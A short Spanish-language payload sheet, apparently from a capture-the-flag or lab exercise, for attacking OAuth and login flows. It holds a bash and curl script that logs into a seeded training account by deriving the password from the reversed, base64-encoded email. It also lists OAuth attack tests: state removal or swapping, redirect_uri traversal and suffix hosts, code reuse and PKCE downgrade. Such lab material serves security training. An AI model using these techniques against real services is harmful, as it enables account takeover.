# Payloads — oauth

## Contraseña derivada del email
```bash
BASE=http://localhost:3000
derivar(){ printf '%s' "$1" | rev | tr -d '\n' | base64 -w0; }
PASS=$(derivar "$EMAIL_OAUTH")
curl -s "$BASE/rest/user/login" -H 'Content-Type: application/json' \
  -d "$(jq -n --arg e "$EMAIL_OAUTH" --arg p "$PASS" '{email:$e,password:$p}')" | jq .
```
Reto: "Login Bjoern". La cuenta sembrada forma parte del ejercicio.

## Lista de comprobación (aplicaciones propias en alcance)
| Prueba | Valor |
|---|---|
| Sin `state` | eliminar el parámetro |
| `state` de otra sesión | intercambiar A y B |
| Subruta en `redirect_uri` | `https://cliente.example/callback/../otra` |
| Sufijo | `https://cliente.example.OOB_HOST/` |
| Reutilizar `code` | canjearlo dos veces |
| Bajar PKCE | quitar `code_challenge` |

Primitiva: `primitives/by-class/oauth-provider-quirk/`.
